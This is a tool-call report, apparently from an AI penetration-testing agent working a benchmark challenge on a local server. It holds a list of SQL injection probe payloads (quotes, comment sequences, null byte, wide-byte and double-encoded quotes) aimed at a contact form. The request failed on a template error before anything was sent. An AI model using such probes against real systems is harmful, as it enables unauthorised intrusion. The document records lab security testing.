# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3N5NVFMaPMrHCg67q6pREbx9Drd
- **Identifier**: probe_syntax_variants

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 1
content-type: application/x-www-form-urlencoded
delay-seconds: 0
form: {}
fuzztag: true
https: auto
max-body-size: 80
max-requests: 13
method: POST
packet: "POST /send.php HTTP/1.1\r\nHost: 127.0.0.1:33084\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: {{len({{params(payload)}})}}\r\n\r\n{{params(payload)}}"
query: {}
redirect-times: 0
runtime_id: 96432b6e-0f00-4fc3-a44b-60c521406c67
timeout: 20
variables:
    payload:
        - email=e@t.com&fullname=a&phone=1&subject=s
        - email=e@t.com&fullname=a%5c&phone=1&subject=s
        - email=e@t.com&fullname=a'&phone=1&subject=s
        - email=e@t.com&fullname=a')&phone=1&subject=s
        - email=e@t.com&fullname=a'||'&phone=1&subject=s
        - email=e@t.com&fullname=a'-- -&phone=1&subject=s
        - email=e@t.com&fullname=a'%23&phone=1&subject=s
        - email=e@t.com&fullname=a&phone=1&subject=s'
        - email=e@t.com&fullname=a&phone=1&subject=s\
        - email=e@t.com&fullname=a&phone=1&subject=s'-- -
        - email=e@t.com&fullname=a&phone=1&subject=s%00
        - email=%BF%27&fullname=a&phone=1&subject=s
        - email=e@t.com&fullname=a%2527&phone=1&subject=s
``````````

## Execution Result Preview

``````````
OBSERVATIONS:
exec yakc with code failed: Panic Stack:
__yak_main__
514 |     if fuzztag {
 515 |         packets, renderErr = fuzz.RenderHTTPTemplate(packet, variables, maxRequests, requestCtx)
 516 |         if renderErr != nil {
 517 >             die(formatFuzzTagRenderFailure(renderErr))
                      ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
 518 |         }
 519 |     }
 520 |     for _, renderedPacket := range packets {

YakVM Panic: FuzzTag render failed before sending: unknown template tag "len". max-requests=13; no request was sent. Recovery: fix the malformed/unknown FuzzTag or missing variable shown above, or set fuzztag=false to send the template literally.[error] exec yakc with code failed: Panic Stack:
__yak_main__
514 |     if fuzztag {
 515 |         packets, renderErr = fuzz.RenderHTTPTemplate(packet, variables, maxRequests, requestCtx)
 516 |         if renderErr != nil {
 517 >             die(formatFuzzTagRenderFailure(renderErr))
                      ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
 518 |         }
 519 |     }
 520 |     for _, renderedPacket := range packets {

YakVM Panic: FuzzTag render failed before sending: unknown template tag "len". max-requests=13; no request was sent. Recovery: fix the malformed/unknown FuzzTag or missing variable shown above, or set fuzztag=false to send the template literally.


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/aispace/1497_session_20261212_b3e6b/task_plan-taske2411740-0005-4ca8-b280-b186a7d1e00c_注入类型判定报错布尔时间对比基线/tool_calls/5_do_http_request_probe_syntax_variants/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/aispace/1497_session_20261212_b3e6b/task_plan-taske2411740-0005-4ca8-b280-b186a7d1e00c_注入类型判定报错布尔时间对比基线/tool_calls/5_do_http_request_probe_syntax_variants/result.txt
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/aispace/1497_session_20261212_b3e6b/task_plan-taske2411740-0005-4ca8-b280-b186a7d1e00c_注入类型判定报错布尔时间对比基线/tool_calls/5_do_http_request_probe_syntax_variants/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/aispace/1497_session_20261212_b3e6b/task_plan-taske2411740-0005-4ca8-b280-b186a7d1e00c_注入类型判定报错布尔时间对比基线/tool_calls/5_do_http_request_probe_syntax_variants/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/aispace/1497_session_20261212_b3e6b/task_plan-taske2411740-0005-4ca8-b280-b186a7d1e00c_注入类型判定报错布尔时间对比基线/tool_calls/5_do_http_request_probe_syntax_variants/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/aispace/1497_session_20261212_b3e6b/task_plan-taske2411740-0005-4ca8-b280-b186a7d1e00c_注入类型判定报错布尔时间对比基线/tool_calls/5_do_http_request_probe_syntax_variants/result.txt)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/aispace/1497_session_20261212_b3e6b/task_plan-taske2411740-0005-4ca8-b280-b186a7d1e00c_注入类型判定报错布尔时间对比基线/tool_calls/5_do_http_request_probe_syntax_variants/manifest.json)
